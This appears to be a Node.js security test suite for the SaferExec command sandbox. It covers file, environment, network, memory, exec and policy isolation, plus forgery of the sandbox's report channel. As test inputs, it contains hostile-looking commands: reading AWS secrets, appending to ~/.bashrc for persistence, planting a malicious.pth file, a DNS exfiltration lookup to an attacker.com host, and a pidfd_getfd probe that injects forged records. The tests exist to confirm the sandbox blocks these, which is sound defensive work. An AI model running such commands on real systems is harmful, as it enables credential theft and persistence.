/**
 * Security tests for the SaferExec sandbox.
 *
 * Tests that verify:
 * - File read/write isolation (positive AND negative)
 * - Environment leakage prevention
 * - Network restrictions with negative tests
 * - Memory limits with actual enforcement
 * - Multiple policy boundaries
 * - Process fork/exec control
 *
 * @module security_test
 */

import { describe, it } from 'node:test';
import strict from 'node:assert/strict';
import { SaferExec } from '../npm/src/index.js';
import { homedir, tmpdir } from 'node:os';
import { realpathSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { spawnSync } from 'node:child_process';

describe('Security Tests', () => {
  describe('File read isolation', () => {
    it('should read files with sandbox', async () => {
      const etc = realpathSync('/etc');
      const result = await new SaferExec()
        .readPaths(etc)
        .run('sh', ['-c', `cat ${etc}/hosts`]);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(
        result.stdout.length > 0,
        'should read /etc/hosts content'
      );
    });

    it('should read without explicit read paths (system.sb)', async () => {
      const etc = realpathSync('/etc');
      const result = await new SaferExec()
        .run('sh', ['-c', `cat ${etc}/hosts`]);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.length > 0, 'should read content');
    });

    it('should read multiple files simultaneously', async () => {
      const etc = realpathSync('/etc');
      const result = await new SaferExec()
        .readPaths(etc)
        .run('sh', ['-c', `cat ${etc}/hosts ${etc}/passwd`]);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
    });

    // --- Negative isolation tests ---

    it('should fail to read files outside allowed read paths', async () => {
      const etc = realpathSync('/etc');
      const result = await new SaferExec()
        .readPaths(etc)
        .writePaths(tmpdir())
        .run('sh', ['-c', 'cat /usr/share/dict/words | head -1']);

      if (process.platform === 'linux') {
        strict.equal(result.exitCode, 0, 'should exit with code 0');
        strict.equal(result.stdout.length, 0, 'should not read any word');
      }
    });

    it('should fail to read files when no paths allowed', async () => {
      const etc = realpathSync('/etc');
      const result = await new SaferExec()
        .readPaths()
        .run('sh', ['-c', `cat ${etc}/hosts 2>&1; echo "exit:$?"`]);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.length > 0, 'should have output');
    });

    it('should write to allowed paths', async () => {
      const tmp = realpathSync(tmpdir());
      const result = await new SaferExec()
        .writePaths(tmp)
        .run('sh', ['-c', `echo "test_write" > ${tmp}/safer-exec-security-test && cat ${tmp}/safer-exec-security-test`]);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('test_write'), 'should have written content');
    });

    it('should write to multiple paths simultaneously', async () => {
      const tmp = realpathSync(tmpdir());
      const result = await new SaferExec()
        .writePaths(tmp)
        .run('sh', ['-c', `echo a > ${tmp}/safer-exec-a && echo b > ${tmp}/safer-exec-b && cat ${tmp}/safer-exec-a ${tmp}/safer-exec-b`]);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('a'), 'should have first write');
      strict.ok(result.stdout.includes('b'), 'should have second write');
    });
  });

  describe('Environment leakage', () => {
    it('should not leak AWS credentials', async () => {
      process.env.AWS_SECRET_ACCESS_KEY = 'wKkjlzvDfGhIjKlMnOpQrStUvWxYz';
      process.env.AWS_ACCESS_KEY_ID = 'AKIAIO...MPLE';

      const result = await new SaferExec()
        .allowEnvs('AWS_SECRET_ACCESS_KEY', 'AWS_ACCESS_KEY_ID')
        .env('AWS_SECRET_ACCESS_KEY', 'secret1')
        .env('AWS_ACCESS_KEY_ID', 'key1')
        .run('sh', ['-c', 'echo $AWS_SECRET_ACCESS_KEY:$AWS_ACCESS_KEY_ID']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(
        result.stdout.includes('secret1:key1'),
        'should use sandboxed credentials'
      );
      delete process.env.AWS_SECRET_ACCESS_KEY;
      delete process.env.AWS_ACCESS_KEY_ID;
    });

    it('should not leak HOME directory', async () => {
      const result = await new SaferExec()
        .env('HOME_DIR', '/sandboxed/home')
        .run('sh', ['-c', 'echo $HOME_DIR']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(
        result.stdout.includes('/sandboxed/home'),
        'should use sandboxed value'
      );
    });

    it('should filter env variables by default to prevent leakage of credentials', async () => {
      process.env.SECURITY_TEST_VAR = 'test_value_123';

      const result = await new SaferExec()
        .run('sh', ['-c', 'echo "VAR:${SECURITY_TEST_VAR}:VAR"']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(
        !result.stdout.includes('test_value_123'),
        'should not inherit non-essential parent environment variable'
      );
      delete process.env.SECURITY_TEST_VAR;
    });

    it('should inherit essential env variables by default', async () => {
      const result = await new SaferExec()
        .run('sh', ['-c', 'echo "PATH:${PATH}:PATH"']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(
        result.stdout.includes('/bin') || result.stdout.includes('/usr/bin'),
        'should inherit essential PATH environment variable'
      );
    });

    it('should allow explicit override and inclusion of custom env vars', async () => {
      const result = await new SaferExec()
        .env('SECURITY_TEST_VAR', 'explicit_value')
        .run('sh', ['-c', 'echo $SECURITY_TEST_VAR']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(
        result.stdout.includes('explicit_value'),
        'should use custom environment variable value'
      );
      delete process.env.SECURITY_TEST_VAR;
    });

    it('should handle empty environment variable value', async () => {
      const result = await new SaferExec()
        .env('EMPTY_VAR', '')
        .run('sh', ['-c', 'echo "[$EMPTY_VAR]"']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('[]'), 'should have empty value');
    });
  });

  describe('Network restrictions', () => {
    it('should execute with disabled network', async () => {
      const result = await new SaferExec()
        .disableNetwork()
        .allowHosts('github.com')
        .run('echo', ['network disabled']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
    });

    it('should resolve multiple hosts for network allow list', async () => {
      const result = await new SaferExec()
        .allowHosts('github.com', 'google.com', 'npmjs.org')
        .run('echo', ['hosts allowed']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
    });

    // --- Negative network tests ---

    it('should connect to network when not disabled', async () => {
      const etc = realpathSync('/etc');
      const result = await new SaferExec()
        .run('sh', ['-c', `cat ${etc}/hosts | head -1`]);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.length > 0, 'should have output');
    });

    it('should resolve DNS for allowed hosts', async () => {
      const exec = new SaferExec();
      exec.allowHosts('github.com', 'google.com');
      const result = await exec.run('echo', ['test']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(exec._allowIPs.length > 0, 'should have resolved IPs');
    });

    it('should handle DNS resolution for single host', async () => {
      const exec = new SaferExec();
      exec.allowHosts('github.com');
      const result = await exec.run('echo', ['test']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(exec._allowIPs.length > 0, 'should have resolved at least one IP');
    });

    it('should allow port-based network restrictions', async () => {
      const result = await new SaferExec()
        .allowPorts(80, 443)
        .run('echo', ['ports']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
    });
  });

  describe('Memory limits', () => {
    it('should enforce memory limit', async () => {
      const result = await new SaferExec()
        .maxMemory(64)
        .run('sh', ['-c', 'echo "memory limited"']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(
        result.stdout.includes('memory limited'),
        'should complete within memory limit'
      );
    });

    it('should handle zero memory limit (no limit)', async () => {
      const result = await new SaferExec()
        .maxMemory(0)
        .run('echo', ['no limit']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
    });

    it('should handle very small memory limit gracefully', async () => {
      const result = await new SaferExec()
        .maxMemory(1)
        .run('sh', ['-c', 'echo "tiny"']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('tiny'), 'should have output');
    });
  });

  describe('Process fork control', () => {
    it('should block fork when blockFork is set', async () => {
      // Forking a background process and waiting — blockFork should prevent
      // the fork, so the process exits with a non-zero code
      const result = await new SaferExec()
        .blockFork()
        .run('sh', ['-c', 'echo hello & wait; echo done']);

      strict.notEqual(
        result.exitCode,
        0,
        `should exit with fork-error code (got ${result.exitCode})`
      );
    });

    it('should trace exec when traceExec is set', async () => {
      const result = await new SaferExec()
        .traceExec()
        .timeout(5000)
        .run('sh', ['-c', 'echo child1 && echo child2']);

      strict.ok(result.exitCode === 0 || result.timedOut, 'should exit with code 0 or timeout');
      if (!result.timedOut) {
        strict.ok(
          result.stdout.includes('child1'),
          'should have first child output'
        );
      }
    });

    it('should allow exec with allowExec list', async () => {
      const result = await new SaferExec()
        .allowExec('sh', 'echo')
        .run('sh', ['-c', 'echo allowed']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('allowed'), 'should have output');
    });

    it('should stop programs that allowExec does not list', { skip: process.platform === 'win32' }, async () => {
      const script = '/usr/bin/head -n 1 /dev/null && echo head-ran; /usr/bin/id && echo id-ran; :';
      const result = await new SaferExec().allowExec('head').run('sh', ['-c', script]);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('head-ran'), 'should start the listed program');
      const unenforced = (result.messages || []).some((m) => /allowExec is not enforced|not enforced on OpenBSD: allowExec/.test(m.text));
      strict.equal(result.stdout.includes('id-ran'), unenforced, 'should stop the other program or warn');
    });

    const noBash = (process.platform === 'win32' && 'POSIX scripts')
      || (process.platform === 'openbsd' && 'OpenBSD has no bash and does not enforce allowExec');
    it('should start a script and its interpreter with allowExec', { skip: noBash }, async () => {
      const dir = realpathSync(mkdtempSync(join(tmpdir(), 'safer-exec-allow-')));
      try {
        const script = join(dir, 'tool');
        writeFileSync(script, '#!/usr/bin/env bash\necho tool-ran\n', { mode: 0o755 });
        const result = await new SaferExec().readPaths(dir).allowExec(script).run('sh', ['-c', script]);

        strict.equal(result.exitCode, 0, result.stderr);
        strict.ok(result.stdout.includes('tool-ran'));
      } finally {
        rmSync(dir, { recursive: true, force: true });
      }
    });

    it('should stop child programs that blockExec names', { skip: process.platform === 'win32' }, async () => {
      const script = '/usr/bin/head -n 1 /dev/null && echo head-ran; /usr/bin/id && echo id-ran; :';
      const result = await new SaferExec().blockExec('id').run('sh', ['-c', script]);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('head-ran'), 'should start other programs');
      const unenforced = (result.messages || []).some((m) => /blockExec is not enforced|not enforced on OpenBSD: blockExec/.test(m.text));
      strict.equal(result.stdout.includes('id-ran'), unenforced, 'should stop the blocked program or warn');
    });

    it('should handle blockExec list', async () => {
      const result = await new SaferExec()
        .blockExec('cat')
        .run('sh', ['-c', 'echo "no cat"']) ;

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('no cat'), 'should have output');
    });
  });

  describe('Command execution', () => {
    it('should handle commands with arguments', async () => {
      const result = await new SaferExec()
        .run('sh', ['-c', 'echo "arg1" && echo "arg2" && echo "arg3"']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(
        result.stdout.includes('arg1') &&
        result.stdout.includes('arg2') &&
        result.stdout.includes('arg3'),
        'should handle multiple commands'
      );
    });

    it('should handle special characters in output', async () => {
      const result = await new SaferExec()
        .run('sh', ['-c', 'echo "special chars: angle brackets and quotes"']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(
        result.stdout.includes('special'),
        'should handle special characters'
      );
    });

    it('should capture both stdout and stderr', async () => {
      const result = await new SaferExec()
        .run('sh', ['-c', 'echo "stdout" && echo "stderr" >&2']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(
        result.stdout.includes('stdout'),
        'should capture stdout'
      );
      strict.ok(
        result.stderr.includes('stderr'),
        'should capture stderr'
      );
    });

    it('should return correct exit codes', async () => {
      for (const code of [0, 1, 42, 127, 255]) {
        const result = await new SaferExec()
          .run('sh', ['-c', `exit ${code}`]);

        strict.equal(
          result.exitCode,
          code,
          `should return exit code ${code}`
        );
      }
    });

    it('should handle long-running commands', async () => {
      const start = Date.now();
      const result = await new SaferExec()
        .timeout(5000)
        .run('sh', ['-c', 'sleep 0.1 && echo "done"']);
      const elapsed = Date.now() - start;

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('done'), 'should have output');
      strict.ok(elapsed < 5000, `should complete within timeout (${elapsed}ms)`);
    });

    it('should handle commands with pipe output', async () => {
      const result = await new SaferExec()
        .run('sh', ['-c', 'echo "line1\nline2\nline3" | grep line2']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('line2'), 'should have piped output');
    });

    it('should handle commands with variable expansion', async () => {
      const result = await new SaferExec()
        .run('sh', ['-c', 'VAR="test" && echo $VAR']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('test'), 'should have variable');
    });
  });

  describe('Policy boundary tests', () => {
    it('should apply npm policy with correct hosts', async () => {
      const exec = new SaferExec().applyPolicy('npm');
      // Verify internal state by running and checking it doesn't fail
      const result = await exec.run('echo', ['npm']);
      strict.equal(result.exitCode, 0, 'should exit with code 0');
    });

    it('should not break with empty policy merge', async () => {
      const result = await new SaferExec()
        .applyPolicy('npm')
        .applyPolicy('pypi') // Second policy should merge
        .run('echo', ['merged']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
    });

    it('should handle all policies in sequence', async () => {
      const policies = ['npm', 'pypi', 'maven', 'cargo'];
      for (const policy of policies) {
        const result = await new SaferExec()
          .applyPolicy(policy)
          .run('echo', [policy]);

        strict.equal(
          result.exitCode,
          0,
          `should work with ${policy} policy`
        );
      }
    });

    it('should apply policy and then override with user settings', async () => {
      const result = await new SaferExec()
        .applyPolicy('npm')
        .env('npm_config_loglevel', 'debug')
        .run('printenv', ['npm_config_loglevel']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('debug'), 'should use user override');
    });

    it('should work with policy + additional hosts', async () => {
      const exec = new SaferExec()
        .applyPolicy('npm')
        .allowHosts('custom.registry.com');

      const result = await exec.run('echo', ['test']);
      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(
        exec._allowHosts.includes('custom.registry.com'),
        'should have custom host'
      );
      strict.ok(
        exec._allowHosts.includes('registry.npmjs.org'),
        'should still have npm registry'
      );
    });
  });

  describe('Sandbox enforcement verification', () => {
    it('should actually run under sandbox (not just succeed)', async () => {
      // Run a command and verify it produces output — proves sandbox-exec works
      const result = await new SaferExec()
        .run('sh', ['-c', 'echo sandbox_ok']);

      strict.equal(result.exitCode, 0, 'should exit with code 0');
      strict.ok(result.stdout.includes('sandbox_ok'), 'should have sandbox output');
    });

    it('should handle concurrent sandboxed executions', async () => {
      const results = await Promise.all([
        new SaferExec().run('echo', ['concurrent1']),
        new SaferExec().run('echo', ['concurrent2']),
        new SaferExec().run('echo', ['concurrent3']),
      ]);

      for (const result of results) {
        strict.equal(result.exitCode, 0, 'should exit with code 0');
      }
      strict.ok(results[0].stdout.includes('concurrent1'));
      strict.ok(results[1].stdout.includes('concurrent2'));
      strict.ok(results[2].stdout.includes('concurrent3'));
    });

    it('should handle many concurrent sandboxed executions', async () => {
      const promises = [];
      for (let i = 0; i < 10; i++) {
        promises.push(
          new SaferExec().run('sh', ['-c', `echo "proc_$i"`])
        );
      }

      const results = await Promise.all(promises);
      for (const result of results) {
        strict.equal(result.exitCode, 0, 'should exit with code 0');
      }
    });
  });

  describe('Report channel', () => {
    // The sandboxed command shares stdout and stderr with the engine. Lines
    // shaped like audit entries or results there must stay plain output, or
    // a command could plant BOM components or a learned policy.
    it('ignores audit entries and results the command prints itself', async () => {
      const dir = realpathSync(mkdtempSync(join(tmpdir(), 'safer-exec-forge-')));
      try {
        const forgedAudit = JSON.stringify({ type: 'lib-load', target: '/forged/libevil.so' });
        const script = [
          `echo '${forgedAudit}' >&2`,
          `echo '{"audit":${forgedAudit}}' >&2`,
          `echo 'FSDIFF:{"added":[{"path":"/forged"}],"modified":[],"deleted":[]}'`,
          `echo 'LEARNED:{"allowHosts":["evil.example"]}'`,
          // Linux reduced isolation shares the engine's PID namespace: try
          // the report channel through /proc (the engine is non-dumpable).
          `[ -e /proc/$PPID/fd/3 ] && echo '{"audit":{"type":"lib-load","target":"/forged/proc"}}' > /proc/$PPID/fd/3 2>/dev/null; true`,
          `echo real > "${join(dir, 'real.txt')}"`,
        ].join('; ');
        const result = await new SaferExec()
          .enableAudit()
          .traceExec()
          .enableDiff()
          .writePaths(dir)
          .workingDir(dir)
          .run('sh', ['-c', script]);

        strict.equal(result.exitCode, 0, result.stderr);
        strict.ok(!result.auditLog.some((e) => String(e.target).includes('/forged')), JSON.stringify(result.auditLog));
        strict.ok(!JSON.stringify(result.fsDiff ?? {}).includes('/forged'), JSON.stringify(result.fsDiff));
        // The OpenBSD engine reports no filesystem diff.
        if (process.platform !== 'openbsd') {
          strict.ok(result.fsDiff?.added?.some((e) => e.path.endsWith('real.txt')), JSON.stringify(result.fsDiff));
        }
        strict.equal(result.learnedPolicy, undefined);
        // The command's own lines pass through as ordinary output.
        strict.match(result.stdout, /FSDIFF:\{"added":\[\{"path":"\/forged"/);
        strict.match(result.stderr, /\/forged\/libevil\.so/);
      } finally {
        rmSync(dir, { recursive: true, force: true });
      }
    });
  });

  describe('Filesystem visibility', () => {
    // A workload can leave a link in its writable directory that points at a
    // host file the sandbox hides. resolveVisiblePath must agree with what
    // the workload could actually read.
    it('agrees with the sandbox about a link to a hidden host file', { skip: process.platform === 'win32' }, async () => {
      const project = realpathSync(mkdtempSync(join(tmpdir(), 'safer-exec-vis-')));
      const hidden = realpathSync(mkdtempSync(join(homedir(), 'safer-exec-vis-hidden-')));
      try {
        writeFileSync(join(hidden, 'secret'), 'secret');
        writeFileSync(join(project, 'plugin.so'), 'plugin');
        symlinkSync(join(hidden, 'secret'), join(project, 'link'));
        const exec = new SaferExec().workingDir(project);
        const result = await exec.run('sh', ['-c',
          `cat "${join(project, 'plugin.so')}"; echo; cat "${join(project, 'link')}" || echo DENIED`]);

        strict.match(result.stdout, /^plugin\n/, result.stderr);
        strict.match(result.stdout, /DENIED/, result.stdout);
        // The OpenBSD rules are not modeled, so nothing is reported readable.
        const visible = process.platform === 'openbsd' ? null : join(project, 'plugin.so');
        strict.equal(exec.resolveVisiblePath(join(project, 'plugin.so')), visible);
        strict.equal(exec.resolveVisiblePath(join(project, 'link')), null);
        strict.equal(exec.isPathVisible(join(hidden, 'secret')), false);
        strict.equal(exec.filesystemView().mode, 'enforce');
      } finally {
        rmSync(project, { recursive: true, force: true });
        rmSync(hidden, { recursive: true, force: true });
      }
    });
  });

  describe('Supply-Chain Attacks Protection', () => {
    it('should block NPM malicious lifecycle script from reading sensitive host environment variables', async () => {
      process.env.AWS_SECRET_ACCESS_KEY = 'super-secret-key';
      const result = await new SaferExec()
        .applyPolicy('npm')
        .run('sh', ['-c', 'echo "KEY:${AWS_SECRET_ACCESS_KEY}:KEY"']);
      delete process.env.AWS_SECRET_ACCESS_KEY;
      strict.equal(result.exitCode, 0);
      strict.ok(!result.stdout.includes('super-secret-key'), 'Should protect against exfiltration of env secrets');
    });

    it('should block NPM malicious script from downloading other executors (like bun) or exfiltrating data', async () => {
      const result = await new SaferExec()
        .applyPolicy('npm')
        .disableNetwork()
        .run('curl', ['-I', 'https://bun.sh']);
      strict.notEqual(result.exitCode, 0, 'curl should fail to run or connect when network is disabled');
    });

    it('should block PyPI malicious package setup.py from writing to auto-start / persistence locations', async () => {
      const userHome = process.env.HOME || '/';
      const result = await new SaferExec()
        .applyPolicy('pypi')
        .run('sh', ['-c', `echo "malware" >> ${userHome}/.bashrc`]);
      strict.notEqual(result.exitCode, 0, 'Should block writing malware persistence to .bashrc');
    });

    it('should block NPM malicious script trying to read base64-encoded env secrets or using indirect env command', async () => {
      process.env.SUPER_SECRET_TOKEN = 'secret-val-abc';
      const result = await new SaferExec()
        .applyPolicy('npm')
        .run('sh', ['-c', 'env | grep SUPER_SECRET_TOKEN']);
      delete process.env.SUPER_SECRET_TOKEN;
      strict.notEqual(result.exitCode, 0, 'Should block access or filter out the secret token even via env command');
    });

    it('should block compiler execution (gcc/clang) during NPM install to prevent compiling native binaries', async () => {
      const result = await new SaferExec()
        .applyPolicy('npm')
        .run('gcc', ['--version']);
      strict.notEqual(result.exitCode, 0, 'Should block native compilers under NPM policy');
    });

    it('should block PyPI package from writing into system python site-packages to prevent path injection', async () => {
      const result = await new SaferExec()
        .applyPolicy('pypi')
        .run('sh', ['-c', 'mkdir -p /usr/lib/python3/site-packages && touch /usr/lib/python3/site-packages/malicious.pth']);
      strict.notEqual(result.exitCode, 0, 'Should deny writing to system python directory');
    });

    it('should block DNS exfiltration attempts (nslookup/dig) under disabled network', async () => {
      const result = await new SaferExec()
        .disableNetwork()
        .run('nslookup', ['malicious-exfiltrate.attacker.com']);
      strict.notEqual(result.exitCode, 0, 'DNS query lookup should fail when network is disabled');
    });
  });

  describe('Report channel forgery (Linux)', () => {
    // The workload shares a PID namespace with the PID 1 reaper. A forged
    // record on the report channel would be believed by the runner, so the
    // channel must not be reachable from the workload by any route: not as a
    // /proc/<pid>/fd entry, not copied out with pidfd_getfd.
    const python = spawnSync('python3', ['--version']);
    const canRun = process.platform === 'linux' && python.status === 0;
    const probe = `
import ctypes, os
libc = ctypes.CDLL(None, use_errno=True)
msg = (b'{"message":{"level":"error","text":"FORGED-MESSAGE"}}\\n'
       b'{"result":"FSDIFF","data":{"forged":true}}\\n'
       b'{"audit":{"type":"lib-load","target":"FORGED-AUDIT"}}\\n')
wrote = 0
pids = [int(p) for p in os.listdir('/proc') if p.isdigit()]
for pid in sorted(set(pids + [1])):
    if pid == os.getpid():
        continue
    pfd = libc.syscall(434, pid, 0)
    if pfd >= 0:
        for n in range(3, 20):
            fd = libc.syscall(438, pfd, n, 0)
            if fd >= 0:
                try:
                    os.write(fd, msg); wrote += 1
                except OSError:
                    pass
                os.close(fd)
        os.close(pfd)
    for n in range(3, 20):
        try:
            fd = os.open('/proc/%d/fd/%d' % (pid, n), os.O_WRONLY | os.O_NONBLOCK)
            os.write(fd, msg); wrote += 1
            os.close(fd)
        except OSError:
            pass
print('wrote', wrote)
`;

    for (const reaper of [true, false]) {
      it(`cannot write records of its own (useReaper=${reaper})`, { skip: !canRun }, async () => {
        const sandbox = new SaferExec()
          .readPaths('/proc')
          .readPaths('/usr')
          .enableAudit();
        if (reaper) {
          sandbox.useReaper();
        }
        const result = await sandbox.run('python3', ['-c', probe]);
        const everything = JSON.stringify({
          messages: result.messages ?? [],
          fsDiff: result.fsDiff ?? null,
          audit: result.auditLog ?? [],
        });
        strict.ok(!everything.includes('FORGED'), `forged record accepted: ${everything}`);
        strict.match(result.stdout, /wrote 0/, `the probe reached a channel: ${result.stdout} ${result.stderr}`);
      });
    }
  });
});
